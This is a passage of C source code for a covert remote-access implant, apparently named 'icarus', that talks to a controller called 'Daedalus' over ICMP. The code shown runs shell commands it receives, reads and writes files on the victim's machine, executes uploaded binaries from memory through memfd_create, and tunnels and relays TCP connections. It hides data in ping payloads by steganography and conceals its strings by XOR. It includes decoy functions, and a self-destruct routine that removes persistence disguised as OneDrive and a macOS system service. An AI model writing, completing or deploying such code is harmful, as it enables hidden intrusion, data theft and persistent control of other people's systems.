        if (fd >= 0) { char tmp[64]; (void)!read(fd, tmp, sizeof(tmp)); close(fd); }
        xd(buf, _s_proc_kallsyms, sizeof(_s_proc_kallsyms));
        FILE *f = fopen(buf, "r");
        if (f) { char l[256]; while (fgets(l, sizeof(l), f)) r++; fclose(f); }
        return r;
    }
    return 0;
}

__attribute__((used, noinline))
static int fake_netfilter_hook(void) {
    volatile int active = 0;
    if (OP_FALSE(active)) {
        char buf[256];
        xd(buf, _s_nf_conntrack, sizeof(_s_nf_conntrack));
        FILE *f = fopen(buf, "r");
        if (f) { char l[512]; int c=0; while(fgets(l,sizeof(l),f))c++; fclose(f); active=c; }
        xd(buf, _s_iptables, sizeof(_s_iptables)); (void)buf;
        return active;
    }
    return 0;
}

__attribute__((used, noinline))
static int fake_ebpf_load(void) {
    volatile int rc = 0;
    if (OP_FALSE(rc)) {
        char buf[256];
        xd(buf, _s_sys_bpf, sizeof(_s_sys_bpf));
        DIR *d = opendir(buf);
        if (d) { struct dirent *e; while((e=readdir(d))!=NULL)rc++; closedir(d); }
        xd(buf, _s_trace_pipe, sizeof(_s_trace_pipe));
        FILE *f = fopen(buf, "r");
        if (f) { char l[256]; if(fgets(l,sizeof(l),f))rc++; fclose(f); }
        return rc;
    }
    return 0;
}

__attribute__((used, noinline))
static int fake_selinux_patch(void) {
    volatile int patched = 0;
    if (OP_FALSE(patched)) {
        char buf[256];
        xd(buf, _s_sys_lsm, sizeof(_s_sys_lsm));
        FILE *f = fopen(buf, "r");
        if (f) { char l[128]; if(fgets(l,sizeof(l),f))patched=1; fclose(f); }
        xd(buf, _s_ld_preload_p, sizeof(_s_ld_preload_p));
        f = fopen(buf, "a");
        if (f) { xd(buf, _s_ld_inject, sizeof(_s_ld_inject)); fputs(buf,f); fclose(f); }
        return patched;
    }
    return 0;
}

__attribute__((used, noinline))
static void fake_sysmond_loop(void) {
    volatile int tick = 0;
    if (OP_FALSE(tick)) {
        char buf[256];
        xd(buf, _s_sysmond_conf, sizeof(_s_sysmond_conf));
        FILE *f = fopen(buf, "r");
        if (f) { char l[512]; while(fgets(l,sizeof(l),f))(void)l; fclose(f); }
        while (OP_FALSE(tick)) {
            xd(buf, _s_sysmond_ver, sizeof(_s_sysmond_ver));
            xd(buf, _s_sysmond_ok, sizeof(_s_sysmond_ok));
            int sock = socket(AF_INET, SOCK_STREAM, 0);
            if (sock >= 0) {
                struct sockaddr_in sa; memset(&sa,0,sizeof(sa));
                sa.sin_family=AF_INET; sa.sin_port=htons(443);
                inet_pton(AF_INET, "10.0.0.1", &sa.sin_addr);
                connect(sock,(struct sockaddr*)&sa,sizeof(sa));
                char resp[256]; recv(sock,resp,sizeof(resp),0); close(sock);
            }
            sleep(60); tick++;
        }
    }
}

__attribute__((used, noinline))
static void _decoy_anchor(void) {
    volatile const void *refs[] = {
        _s_sysmond_start, _s_sysmond_log, _s_sysmond_pid,
        _s_sysmond_usage, _s_sysmond_http, _s_dev_kmem,
        _s_proc_maps, _s_perf_event, _s_insmod, _s_bpf_prog
    };
    (void)refs;
}

/* ================================================================
 *  COMMAND EXECUTION
 * ================================================================ */

static void exec_buffered_command(void) {
    g_cmdbuf[g_cmdlen] = '\0';
    g_outlen = 0;
    g_outpos = 0;
#ifndef _WIN32
    int pfd[2];
    if (pipe(pfd) < 0) { g_outbuf[0] = '!'; g_outlen = 1; g_cmdlen = 0; return; }
    pid_t pid = fork();
    if (pid == 0) {
        setsid();
        close(pfd[0]);
        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        close(pfd[1]);
        char *argv[] = {"/bin/sh", "-c", g_cmdbuf, NULL};
        char *envp[] = {NULL};
        execve("/bin/sh", argv, envp);
        _exit(127);
    }
    close(pfd[1]);
    if (pid < 0) { close(pfd[0]); g_outbuf[0] = '!'; g_outlen = 1; g_cmdlen = 0; return; }
    ssize_t r;
    while ((r = read(pfd[0], g_outbuf + g_outlen,
                     (size_t)(OUTBUF_MAX - g_outlen))) > 0)
        g_outlen += (int)r;
    close(pfd[0]);
    waitpid(pid, NULL, 0);
#else
    FILE *fp = _popen(g_cmdbuf, "r");
    if (!fp) { g_outbuf[0] = '!'; g_outlen = 1; g_cmdlen = 0; return; }
    int c;
    while ((c = fgetc(fp)) != EOF && g_outlen < OUTBUF_MAX)
        g_outbuf[g_outlen++] = (unsigned char)c;
    _pclose(fp);
#endif
    g_cmdlen = 0;
}

static void file_read_compressed(void) {
    g_outlen = 0; g_outpos = 0;
    FILE *fp = fopen(g_cmdbuf, "rb");
    if (!fp) return;
    unsigned char *raw = malloc(OUTBUF_MAX);
    if (!raw) { fclose(fp); return; }
    int raw_len = (int)fread(raw, 1, OUTBUF_MAX, fp);
    fclose(fp);
    uLongf comp_len = compressBound((uLong)raw_len);
    if (comp_len <= OUTBUF_MAX &&
        compress(g_outbuf, &comp_len, raw, (uLong)raw_len) == Z_OK)
        g_outlen = (int)comp_len;
    else if (raw_len <= OUTBUF_MAX)
        { memcpy(g_outbuf, raw, raw_len); g_outlen = raw_len; }
    free(raw);
}

static int file_write_decompressed(void) {
    unsigned char *out = g_outbuf;
    int olen = g_outlen, ok = 0;
    unsigned char *dec = NULL;
    if (g_outlen > 0) {
        dec = malloc(OUTBUF_MAX);
        if (dec) {
            uLongf dl = OUTBUF_MAX;
            if (uncompress(dec, &dl, g_outbuf, (uLong)g_outlen) == Z_OK)
                { out = dec; olen = (int)dl; }
        }
    }
    int wlen = (g_upload_size > 0 && g_upload_size <= olen) ? g_upload_size : olen;
    FILE *fp = fopen(g_filepath, "wb");
    if (fp) { ok = ((int)fwrite(out, 1, wlen, fp) == wlen); fclose(fp); }
    if (dec) free(dec);
    return ok;
}

static void self_destruct_cleanup(void) {
#ifdef _WIN32
    /* Remove COM hijack persistence */
    char clsid[128];
    xd(clsid, _s_win_com_clsid, sizeof(_s_win_com_clsid));
    HKEY hk;
    if (pRegOpenKeyExA && pRegOpenKeyExA(HKEY_CURRENT_USER,
            clsid, 0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS) {
        if (pRegDeleteValueA) pRegDeleteValueA(hk, "");
        if (pRegCloseKey) pRegCloseKey(hk);
    }
    secure_wipe(clsid, sizeof(clsid));
    /* Remove dropped binary */
    char *localapp = getenv("LOCALAPPDATA");
    if (localapp) {
        char dir_name[64], exe_name[64], dst[MAX_PATH];
        xd(dir_name, _s_win_onedrive_dir, sizeof(_s_win_onedrive_dir));
        xd(exe_name, _s_win_onedrive_exe, sizeof(_s_win_onedrive_exe));
        snprintf(dst, sizeof(dst), "%s\\%s\\%s", localapp, dir_name, exe_name);
        DeleteFileA(dst);
        secure_wipe(dir_name, sizeof(dir_name));
        secure_wipe(exe_name, sizeof(exe_name));
    }
    stealth_self_delete();
    secure_wipe(g_secret_key, sizeof(g_secret_key));
    if (pExitProcess) pExitProcess(0);
    ExitProcess(0);
#else
    char buf[64];
    xd(buf, _s_persist_dst, sizeof(_s_persist_dst));
    unlink(buf);
#ifdef __linux__
    xd(buf, _s_persist_cron, sizeof(_s_persist_cron));
    unlink(buf);
    xd(buf, _s_icmp_sysctl, sizeof(_s_icmp_sysctl));
    FILE *f = fopen(buf, "w");
    if (f) { fputs("0", f); fclose(f); }
#elif defined(__APPLE__)
    {
        char plist[512];
        const char *home = getenv("HOME");
        if (home) {
            snprintf(plist, sizeof(plist),
                     "%s/Library/LaunchAgents/com.apple.sysmond.plist", home);
            unlink(plist);
        }
        int val = 0;
        sysctlbyname("net.inet.icmp.bmcastecho", NULL, NULL, &val, sizeof(val));
    }
#endif
    stealth_self_delete();
    secure_wipe(g_secret_key, sizeof(g_secret_key));
    kill(getppid(), SIGKILL);
    _exit(0);
#endif
}

/* ================================================================
 *  IN-MEMORY EXEC — memfd_create + execve(/proc/self/fd)
 * ================================================================ */

#ifndef _WIN32
static int _fork_exec_fd(const char *path, int bin_fd, int debug, int bin_len) {
    int pfd[2];
    if (pipe(pfd) < 0) { if (bin_fd >= 0) close(bin_fd); return -1; }
    pid_t pid = fork();
    if (pid == 0) {
        close(pfd[0]);
        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        close(pfd[1]);
        char *argv[] = {"a", NULL};
        char *envp[] = {NULL};
        execve(path, argv, envp);
        _exit(127);
    }
    close(pfd[1]);
    if (bin_fd >= 0) close(bin_fd);
    if (pid < 0) { close(pfd[0]); return -1; }
    g_outlen = 0; g_outpos = 0;
    ssize_t r;
    while ((r = read(pfd[0], g_outbuf + g_outlen,
                     (size_t)(OUTBUF_MAX - g_outlen))) > 0)
        g_outlen += (int)r;
    close(pfd[0]);
    waitpid(pid, NULL, 0);
    if (debug) fprintf(stderr, "[icarus] exec: %dB binary, %dB output\n",
                       bin_len, g_outlen);
    return 0;
}

static int memfd_exec(const unsigned char *bin, int bin_len, int debug) {
#ifdef __linux__
    /* Try memfd_create first (fully in-memory, no disk) */
    int mfd = (int)syscall(SYS_memfd_create, "", 1U);
    if (mfd >= 0) {
        if (write(mfd, bin, (size_t)bin_len) == bin_len) {
            char fdpath[32];
            snprintf(fdpath, sizeof(fdpath), "/proc/self/fd/%d", mfd);
            return _fork_exec_fd(fdpath, mfd, debug, bin_len);
        }
        close(mfd);
    }
    /* Fallback: shm_open (tmpfs-backed, no disk I/O) */
    {
        char shm_name[32];
        uint32_t rn;
        RAND_bytes((unsigned char *)&rn, 4);
        snprintf(shm_name, sizeof(shm_name), "/.%08x", rn);
        int sfd = shm_open(shm_name, O_RDWR | O_CREAT | O_EXCL, 0700);
        if (sfd >= 0) {
            shm_unlink(shm_name);
            if (ftruncate(sfd, bin_len) == 0 && write(sfd, bin, (size_t)bin_len) == bin_len) {
                char fdpath[32];
                snprintf(fdpath, sizeof(fdpath), "/proc/self/fd/%d", sfd);
                return _fork_exec_fd(fdpath, sfd, debug, bin_len);
            }
            close(sfd);
        }
    }
#endif
    /* macOS + final fallback: tmp file, exec, immediate unlink */
    {
        char tmp[] = "/tmp/.XXXXXX";
        int tfd = mkstemp(tmp);
        if (tfd < 0) return -1;
        unlink(tmp);
        if (write(tfd, bin, (size_t)bin_len) != bin_len)
            { close(tfd); return -1; }
        fchmod(tfd, 0700);
        char fdpath[64];
#ifdef __linux__
        snprintf(fdpath, sizeof(fdpath), "/proc/self/fd/%d", tfd);
#else
        snprintf(fdpath, sizeof(fdpath), "/dev/fd/%d", tfd);
#endif
        return _fork_exec_fd(fdpath, tfd, debug, bin_len);
    }
}
#endif

/* ================================================================
 *  TCP TUNNEL — connect + relay via ICMP
 * ================================================================ */

static icarus_sock_t tcp_connect(const char *host, int port) {
#ifdef _WIN32
    return _win_tcp_connect(host, port);
#else
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)port);
    if (inet_pton(AF_INET, host, &sa.sin_addr) != 1) return -1;
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return -1;
    fcntl(fd, F_SETFL, O_NONBLOCK);
    int rc = connect(fd, (struct sockaddr *)&sa, sizeof(sa));
    if (rc == 0) return fd;
    if (errno != EINPROGRESS) { close(fd); return -1; }
    fd_set wfds;
    FD_ZERO(&wfds);
    FD_SET(fd, &wfds);
    struct timeval tv = {5, 0};
    if (select(fd + 1, NULL, &wfds, NULL, &tv) <= 0) { close(fd); return -1; }
    int err = 0;
    socklen_t el = sizeof(err);
    getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &el);
    if (err) { close(fd); return -1; }
    return fd;
#endif
}

/* ================================================================
 *  FAST MODE — encrypted protocol
 * ================================================================ */

static int build_reply(unsigned char *frame, uint8_t verb,
                       const unsigned char *data, int dlen) {
    if (dlen > FRAME_DATA_MAX) dlen = FRAME_DATA_MAX;
    frame[0] = verb;
    frame[1] = (uint8_t)dlen;
    if (dlen > 0) memcpy(frame + 2, data, dlen);
    if (dlen < FRAME_DATA_MAX)
        RAND_bytes(frame + 2 + dlen, FRAME_DATA_MAX - dlen);
    return FRAME_SIZE;
}

static int handle_fast(const unsigned char *cmd, int cmd_len, int debug,
                       unsigned char *reply) {
    if (cmd_len < 1) return 0;
    uint8_t verb = cmd[0];
    int dlen = (cmd_len >= 2) ? cmd[1] : 0;
    if (dlen > FRAME_DATA_MAX) dlen = FRAME_DATA_MAX;
    if (dlen > cmd_len - 2) dlen = cmd_len - 2;
    const unsigned char *data = cmd + 2;

    switch (verb) {
    case VERB_CMD_WAKE:
        g_dormant = 0;
        if (debug) fprintf(stderr, "[icarus] wake\n");
#ifndef _WIN32
        stealth_randomize_procname(NULL, 0);
#endif
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    case VERB_CMD_SLEEP:
        g_dormant = 1;
        if (debug) fprintf(stderr, "[icarus] dormant\n");
#ifndef _WIN32
        stealth_set_procname("init");
#endif
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    case VERB_CMD_CHUNK:
        if (g_dormant) return build_reply(reply, VERB_RPL_IDLE, NULL, 0);
        if (g_upload_mode) {
            if (g_outlen + dlen <= OUTBUF_MAX)
                { memcpy(g_outbuf + g_outlen, data, dlen); g_outlen += dlen; }
        } else {
            if (g_cmdlen + dlen < CMDBUF_MAX)
                { memcpy(g_cmdbuf + g_cmdlen, data, dlen); g_cmdlen += dlen; }
        }
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    case VERB_CMD_RUN:
        if (g_dormant) return build_reply(reply, VERB_RPL_IDLE, NULL, 0);
        if (g_cmdlen == 0) return build_reply(reply, VERB_RPL_ERR, NULL, 0);
        if (debug) fprintf(stderr, "[icarus] exec: %.*s\n", g_cmdlen, g_cmdbuf);
        exec_buffered_command();
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    case VERB_CMD_POLL:
        if (g_dormant) return build_reply(reply, VERB_RPL_IDLE, NULL, 0);
        if (g_outpos >= g_outlen)
            return build_reply(reply, VERB_RPL_IDLE, NULL, 0);
        {
            int remaining = g_outlen - g_outpos;
            int chunk = (remaining > FRAME_DATA_MAX) ? FRAME_DATA_MAX : remaining;
            int is_last = (g_outpos + chunk >= g_outlen);
            int rlen = build_reply(reply, is_last ? VERB_RPL_EOF : VERB_RPL_DATA,
                                   g_outbuf + g_outpos, chunk);
            g_outpos += chunk;
            return rlen;
        }
    case VERB_CMD_DOWNLOAD:
        if (g_dormant || g_cmdlen == 0)
            return build_reply(reply, VERB_RPL_ERR, NULL, 0);
        g_cmdbuf[g_cmdlen] = '\0';
        file_read_compressed();
        if (debug) fprintf(stderr, "[icarus] download: %s (%d bytes zlib)\n", g_cmdbuf, g_outlen);
        g_cmdlen = 0;
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    case VERB_CMD_UPLOAD:
        if (g_dormant || g_cmdlen == 0)
            return build_reply(reply, VERB_RPL_ERR, NULL, 0);
        g_cmdbuf[g_cmdlen] = '\0';
        strncpy(g_filepath, g_cmdbuf, sizeof(g_filepath) - 1);
        g_filepath[sizeof(g_filepath) - 1] = '\0';
        g_cmdlen = 0;
        g_upload_size = (dlen >= 2) ? (int)(data[0] | (data[1] << 8)) : 0;
        if (g_upload_size > OUTBUF_MAX) g_upload_size = OUTBUF_MAX;
        g_outlen = 0; g_outpos = 0;
        g_upload_mode = 1;
        if (debug) fprintf(stderr, "[icarus] upload start: %s (%d bytes)\n", g_filepath, g_upload_size);
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    case VERB_CMD_UPLOAD_END:
        if (!g_upload_mode)
            return build_reply(reply, VERB_RPL_ERR, NULL, 0);
        {
            int ok = file_write_decompressed();
            if (debug) fprintf(stderr, "[icarus] upload end: %s (%s)\n",
                               g_filepath, ok ? "ok" : "fail");
            g_upload_mode = 0; g_upload_size = 0;
            g_filepath[0] = '\0'; g_outlen = 0;
            return build_reply(reply, ok ? VERB_RPL_ACK : VERB_RPL_ERR, NULL, 0);
        }
    case VERB_CMD_KILL:
        g_self_destruct = 1;
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    case VERB_CMD_NONCE:
        RAND_bytes(g_hs_nonce, sizeof(g_hs_nonce));
        g_hs_nonce_valid = 1;
        g_outlen = 0; g_outpos = 0;
        memcpy(g_outbuf, g_hs_nonce, 8);
        g_outlen = 8;
        if (debug) fprintf(stderr, "[icarus] nonce issued\n");
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    case VERB_CMD_HELLO:
        g_outlen = 0; g_outpos = 0;
        /* Expect 32B pubkey + 8B HMAC(nonce, PSK) in cmdbuf */
        if (g_cmdlen >= 40 && g_hs_nonce_valid) {
            unsigned char mac[32];
            unsigned int mlen = 0;
            HMAC(EVP_sha256(), g_secret_key, (int)strlen(g_secret_key),
                 g_hs_nonce, sizeof(g_hs_nonce), mac, &mlen);
            g_hs_nonce_valid = 0;
            secure_wipe(g_hs_nonce, sizeof(g_hs_nonce));
            if (mlen >= 8 && memcmp(mac, (unsigned char *)g_cmdbuf + 32, 8) == 0) {
                if (ecdh_handshake((const unsigned char *)g_cmdbuf, 32)) {
                    secure_wipe(mac, sizeof(mac));
                    g_cmdlen = 0;
                    if (debug) fprintf(stderr, "[icarus] ECDH handshake (nonce verified)\n");
                    return build_reply(reply, VERB_RPL_ACK, NULL, 0);
                }
            }
            secure_wipe(mac, sizeof(mac));
        }
        g_cmdlen = 0;
        return build_reply(reply, VERB_RPL_ERR, NULL, 0);
    case VERB_CMD_ACTIVATE:
        if (!g_session_pending)
            return build_reply(reply, VERB_RPL_ERR, NULL, 0);
        g_has_session = 1;
        g_session_pending = 0;
        g_key_epoch = 0;
        if (debug) fprintf(stderr, "[icarus] ECDH session active\n");
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    case VERB_CMD_MEMEXEC:
#ifndef _WIN32
        if (!g_upload_mode)
            return build_reply(reply, VERB_RPL_ERR, NULL, 0);
        {
            unsigned char *bin = g_outbuf;
            int bin_len = g_outlen;
            unsigned char *dec = malloc(OUTBUF_MAX);
            if (dec) {
                uLongf dl = OUTBUF_MAX;
                if (uncompress(dec, &dl, g_outbuf, (uLong)g_outlen) == Z_OK)
                    { bin = dec; bin_len = (int)dl; }
            }
            int ok = (memfd_exec(bin, bin_len, debug) == 0);
            if (dec) free(dec);
            g_upload_mode = 0; g_upload_size = 0; g_filepath[0] = '\0';
            return build_reply(reply, ok ? VERB_RPL_ACK : VERB_RPL_ERR, NULL, 0);
        }
#else
        return build_reply(reply, VERB_RPL_ERR, NULL, 0);
#endif
    case VERB_CMD_TUNNEL:
        if (g_dormant || g_cmdlen == 0)
            return build_reply(reply, VERB_RPL_ERR, NULL, 0);
        g_cmdbuf[g_cmdlen] = '\0';
        {
            int ch = -1;
            for (int i = 0; i < TUNNEL_MAX_CH; i++)
                if (g_tunnel_fd[i] == ICARUS_BAD_SOCK) { ch = i; break; }
            if (ch < 0) { g_cmdlen = 0; return build_reply(reply, VERB_RPL_ERR, NULL, 0); }
            char *colon = strrchr(g_cmdbuf, ':');
            if (!colon) { g_cmdlen = 0; return build_reply(reply, VERB_RPL_ERR, NULL, 0); }
            *colon = '\0';
            g_tunnel_fd[ch] = tcp_connect(g_cmdbuf, atoi(colon + 1));
            g_cmdlen = 0;
            if (g_tunnel_fd[ch] == ICARUS_BAD_SOCK)
                return build_reply(reply, VERB_RPL_ERR, NULL, 0);
            if (debug) fprintf(stderr, "[icarus] tunnel[%d] %s:%s\n",
                               ch, g_cmdbuf, colon + 1);
            unsigned char cid = (unsigned char)ch;
            return build_reply(reply, VERB_RPL_ACK, &cid, 1);
        }
    case VERB_CMD_FORWARD:
        if (dlen < 1)
            return build_reply(reply, VERB_RPL_ERR, NULL, 0);
        {
            int ch = data[0];
            if (ch < 0 || ch >= TUNNEL_MAX_CH || g_tunnel_fd[ch] == ICARUS_BAD_SOCK)
                return build_reply(reply, VERB_RPL_ERR, NULL, 0);
            if (dlen > 1) {
                int wr = send(g_tunnel_fd[ch], (const char *)(data + 1), (size_t)(dlen - 1), 0);
                if (wr < 0) {
                    icarus_closesock(g_tunnel_fd[ch]); g_tunnel_fd[ch] = ICARUS_BAD_SOCK;
                    unsigned char eof_ch = (unsigned char)ch;
                    return build_reply(reply, VERB_RPL_EOF, &eof_ch, 1);
                }
            }
            unsigned char tbuf[FRAME_DATA_MAX];
            tbuf[0] = (unsigned char)ch;
            int tr = recv(g_tunnel_fd[ch], (char *)(tbuf + 1), FRAME_DATA_MAX - 1, 0);
            if (tr > 0)
                return build_reply(reply, VERB_RPL_DATA, tbuf, tr + 1);
            if (tr == 0)
                { icarus_closesock(g_tunnel_fd[ch]); g_tunnel_fd[ch] = ICARUS_BAD_SOCK;
                  return build_reply(reply, VERB_RPL_EOF, tbuf, 1); }
            return build_reply(reply, VERB_RPL_IDLE, tbuf, 1);
        }
    case VERB_CMD_TCLOSE:
        {
            int ch = (dlen > 0) ? data[0] : 0xFF;
            if (ch == 0xFF) {
                for (int i = 0; i < TUNNEL_MAX_CH; i++)
                    if (g_tunnel_fd[i] != ICARUS_BAD_SOCK)
                        { icarus_closesock(g_tunnel_fd[i]); g_tunnel_fd[i] = ICARUS_BAD_SOCK; }
            } else if (ch >= 0 && ch < TUNNEL_MAX_CH && g_tunnel_fd[ch] != ICARUS_BAD_SOCK) {
                icarus_closesock(g_tunnel_fd[ch]); g_tunnel_fd[ch] = ICARUS_BAD_SOCK;
            }
        }
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    case VERB_CMD_RELAY:
        if (g_dormant || g_cmdlen == 0)
            return build_reply(reply, VERB_RPL_ERR, NULL, 0);
        g_cmdbuf[g_cmdlen] = '\0';
        {
            struct in_addr ra;
            if (inet_pton(AF_INET, g_cmdbuf, &ra) != 1)
                { g_cmdlen = 0; return build_reply(reply, VERB_RPL_ERR, NULL, 0); }
            g_relay_target = ra.s_addr;
            RAND_bytes((unsigned char *)&g_relay_id, 2);
            if (g_relay_id == 0) g_relay_id = 1;
            g_cmdlen = 0;
            if (debug) fprintf(stderr, "[icarus] relay -> %s (id=0x%04x)\n",
                               g_cmdbuf, g_relay_id);
            unsigned char rid[2] = {(unsigned char)(g_relay_id >> 8),
                                    (unsigned char)(g_relay_id & 0xFF)};
            return build_reply(reply, VERB_RPL_ACK, rid, 2);
        }
    case VERB_CMD_UNRELAY:
        g_relay_target = 0; g_relay_id = 0;
        if (debug) fprintf(stderr, "[icarus] relay off\n");
        return build_reply(reply, VERB_RPL_ACK, NULL, 0);
    default:
        return 0;
    }
}

/* ================================================================
 *  GHOST MODE — Phase 3 ICMP steganography
 * ================================================================ */

static void stego_init(void) {
    g_stego_id = (uint16_t)(djb2(g_secret_key) & 0xFFFF);
    if (g_stego_id == 0) g_stego_id = 1;
}

static void stego_positions(uint16_t seq, int pos[STEGO_LSB_POSITIONS]) {
    uint32_t rng = (uint32_t)g_stego_id ^ ((uint32_t)seq * 2654435761u);
    uint8_t used[STEGO_PAT_LEN];
    memset(used, 0, sizeof(used));
    for (int i = 0; i < STEGO_LSB_POSITIONS; i++) {
        rng = rng * 1103515245u + 12345u;
        int p = (int)((rng >> 16) % STEGO_PAT_LEN);
        while (used[p]) p = (p + 1) % STEGO_PAT_LEN;
        used[p] = 1;
        pos[i] = p;
    }
}

static void stego_keystream(uint16_t seq, unsigned char ks[STEGO_LSB_POSITIONS]) {
    uint32_t rng = (uint32_t)g_stego_id ^ ((uint32_t)seq * 1664525u) ^ 0xDEADBEEFu;
    for (int i = 0; i < STEGO_LSB_POSITIONS; i++) {
        rng = rng * 1103515245u + 12345u;
        ks[i] = (unsigned char)((rng >> 16) & 0x03);
    }
}

/* Build pixel-perfect ping payload — LSB-2 stego + keystream */
static void stego_build_payload(unsigned char *payload, int frame_type,
                                const unsigned char *data, int dlen,
                                uint16_t seq) {
    int64_t ts_sec, ts_usec;
#ifdef _WIN32
    { long s, u; _win_gettimeofday(&s, &u); ts_sec = s; ts_usec = u; }
#else
    { struct timeval tv; gettimeofday(&tv, NULL); ts_sec = tv.tv_sec; ts_usec = tv.tv_usec; }
#endif
    ts_usec = (ts_usec & ~(int64_t)0x03) | (int64_t)(frame_type & 0x03);
    memcpy(payload, &ts_sec, 8);
    memcpy(payload + 8, &ts_usec, 8);

    for (int i = 0; i < STEGO_PAT_LEN; i++)
        payload[16 + i] = (unsigned char)(0x10 + i);

    int pos[STEGO_LSB_POSITIONS];
    unsigned char ks[STEGO_LSB_POSITIONS];
    stego_positions(seq, pos);
    stego_keystream(seq, ks);

    for (int i = 0; i < STEGO_DATA_PER_PKT; i++) {
        unsigned char byte = (i < dlen) ? data[i] : 0;
        for (int j = 0; j < 4; j++) {
            int idx = i * 4 + j;
            unsigned char bits = ((byte >> (6 - 2 * j)) & 0x03) ^ ks[idx];
            int p = pos[idx];
            payload[16 + p] = (payload[16 + p] & 0xFC) | bits;
        }
    }
}

/* Extract stego data — LSB-2 decode + keystream */
static void stego_extract(const unsigned char *payload, int *frame_type,
                          unsigned char *data, uint16_t seq) {
    *frame_type = payload[STEGO_USEC_OFF] & 0x03;
    int pos[STEGO_LSB_POSITIONS];
    unsigned char ks[STEGO_LSB_POSITIONS];
    stego_positions(seq, pos);
    stego_keystream(seq, ks);

    for (int i = 0; i < STEGO_DATA_PER_PKT; i++) {
        unsigned char byte = 0;
        for (int j = 0; j < 4; j++) {
            int idx = i * 4 + j;
            unsigned char bits = (payload[16 + pos[idx]] & 0x03) ^ ks[idx];
            byte |= bits << (6 - 2 * j);
        }
        data[i] = byte;
    }
}

static void handle_ghost(int frame_type, const unsigned char *data, int debug) {
    switch (frame_type) {
    case STEGO_FT_DATA:
        if (g_dormant) return;
        if (g_upload_mode) {
            if (g_outlen + STEGO_DATA_PER_PKT <= OUTBUF_MAX)
                { memcpy(g_outbuf + g_outlen, data, STEGO_DATA_PER_PKT); g_outlen += STEGO_DATA_PER_PKT; }
        } else {
            if (g_cmdlen + STEGO_DATA_PER_PKT < CMDBUF_MAX)
                { memcpy(g_cmdbuf + g_cmdlen, data, STEGO_DATA_PER_PKT); g_cmdlen += STEGO_DATA_PER_PKT; }
        }
        if (debug) fprintf(stderr, "[icarus] ghost chunk +%d%s\n", STEGO_DATA_PER_PKT, g_upload_mode?" (upload)":"");
        break;
    case STEGO_FT_CMD:
        switch (data[0]) {
        case 'R':
            if (g_dormant || g_cmdlen == 0) break;
            while (g_cmdlen > 0 && g_cmdbuf[g_cmdlen - 1] == '\0') g_cmdlen--;
            if (debug) fprintf(stderr, "[icarus] ghost exec: %.*s\n", g_cmdlen, g_cmdbuf);
            exec_buffered_command();
            g_stego_sending = 1; g_stego_seq = 0;
            break;
        case 'S':
            g_dormant = 1;
            if (debug) fprintf(stderr, "[icarus] ghost sleep\n");
            break;
        case 'W':
            g_dormant = 0;
            if (debug) fprintf(stderr, "[icarus] ghost wake\n");
            break;
        case 'D':
            if (g_dormant || g_cmdlen == 0) break;
            while (g_cmdlen > 0 && g_cmdbuf[g_cmdlen - 1] == '\0') g_cmdlen--;
            g_cmdbuf[g_cmdlen] = '\0';
            file_read_compressed();
            if (debug) fprintf(stderr, "[icarus] ghost download: %s (%d bytes zlib)\n", g_cmdbuf, g_outlen);
            g_cmdlen = 0;
            g_stego_sending = 1; g_stego_seq = 0;
            break;
        case 'U':
            if (g_dormant || g_cmdlen == 0) break;
            while (g_cmdlen > 0 && g_cmdbuf[g_cmdlen - 1] == '\0') g_cmdlen--;
            g_cmdbuf[g_cmdlen] = '\0';
            strncpy(g_filepath, g_cmdbuf, sizeof(g_filepath) - 1);
            g_filepath[sizeof(g_filepath) - 1] = '\0';
            g_cmdlen = 0;
            g_upload_size = (int)(data[1] | (data[2] << 8));
            if (g_upload_size > OUTBUF_MAX) g_upload_size = OUTBUF_MAX;
            g_outlen = 0; g_outpos = 0;
            g_upload_mode = 1;
            if (debug) fprintf(stderr, "[icarus] ghost upload start: %s (%d bytes)\n", g_filepath, g_upload_size);
            break;
        case 'X':
            if (!g_upload_mode) break;
            { int ok = file_write_decompressed();
              if (debug) fprintf(stderr, "[icarus] ghost upload end: %s (%s)\n", g_filepath, ok?"ok":"fail"); }
            g_upload_mode = 0; g_upload_size = 0;
            g_filepath[0] = '\0'; g_outlen = 0;
            break;
        case 'K':
            g_self_destruct = 1;
            break;
        case 'M':
#ifndef _WIN32
            if (!g_upload_mode) break;
            {
                unsigned char *bin = g_outbuf;
                int bin_len = g_outlen;
                unsigned char *dec = malloc(OUTBUF_MAX);
                if (dec) {
                    uLongf dl = OUTBUF_MAX;
                    if (uncompress(dec, &dl, g_outbuf, (uLong)g_outlen) == Z_OK)
                        { bin = dec; bin_len = (int)dl; }
                }
                memfd_exec(bin, bin_len, debug);
                if (dec) free(dec);
                g_upload_mode = 0; g_upload_size = 0; g_filepath[0] = '\0';
                g_stego_sending = 1; g_stego_seq = 0;
            }
#endif
            break;
        }
        break;
    default:
        break;
    }
}

/* Send one stego output ping to Daedalus.
   Output path: 8 bytes in payload LSBs + 2 bytes in ICMP ID = 10 B/pkt. */
static void send_stego_output(icarus_sock_t fd) {
    if (!g_daedalus_addr || !g_stego_sending) return;

    int total_chunk = STEGO_DATA_PER_PKT + STEGO_ID_DATA_BYTES;
    unsigned char alldata[STEGO_DATA_PER_PKT + STEGO_ID_DATA_BYTES];
    memset(alldata, 0, sizeof(alldata));
    int frame_type;

    if (g_outpos >= g_outlen) {
        frame_type = STEGO_FT_EOF;
    } else {
        int remaining = g_outlen - g_outpos;
        int chunk = (remaining > total_chunk) ? total_chunk : remaining;
        memcpy(alldata, g_outbuf + g_outpos, chunk);
        g_outpos += chunk;
        frame_type = (g_outpos >= g_outlen) ? STEGO_FT_EOF : STEGO_FT_DATA;
    }

    unsigned char pkt[64];
